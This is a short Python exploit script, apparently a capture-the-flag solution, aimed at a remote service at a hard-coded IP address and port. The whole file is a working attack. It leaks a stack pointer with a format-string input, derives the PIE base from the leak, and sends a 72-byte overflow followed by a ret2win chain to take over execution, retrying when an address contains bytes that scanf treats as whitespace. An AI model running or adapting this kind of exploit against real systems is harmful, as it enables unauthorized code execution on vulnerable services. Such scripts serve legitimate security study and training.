import re
import socket
import struct

HOST, PORT = "34.100.195.217", 5000
WHITESPACE = b"\x09\x0a\x0b\x0c\x0d\x20"

def recv_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

for attempt in range(1, 21):
    with socket.create_connection((HOST, PORT), timeout=8) as sock:
        sock.settimeout(4)

        try:
            recv_until(sock, b"Enter input: ")
        except TimeoutError:
            pass

        sock.sendall(b"%15$p\n")
        response = recv_until(sock, b"Enter input again: ")

        match = re.search(rb"0x([0-9a-fA-F]+)", response)
        if not match:
            raise RuntimeError(f"No pointer leak received: {response!r}")

        leak = int(match.group(1), 16)
        if leak & 0xfff != 0x20c:
            raise RuntimeError(f"Unexpected leak: {leak:#x}")

        base = leak - 0x120c
        ret = base + 0x1158
        win = base + 0x1169
        chain = struct.pack("<QQ", ret, win)

        if any(byte in WHITESPACE for byte in chain):
            print(f"Attempt {attempt}: address has scanf whitespace; retrying")
            continue

        print(response.decode("latin-1", errors="replace"), end="")
        print(f"PIE base: {base:#x}; sending ret2win payload")
        sock.sendall(b"A" * 72 + chain + b"\n")

        output = bytearray()
        while True:
            try:
                chunk = sock.recv(4096)
            except TimeoutError:
                break
            if not chunk:
                break
            output.extend(chunk)

        print(output.decode("latin-1", errors="replace"), end="")
        break
else:
    raise RuntimeError("No usable address after 20 connections")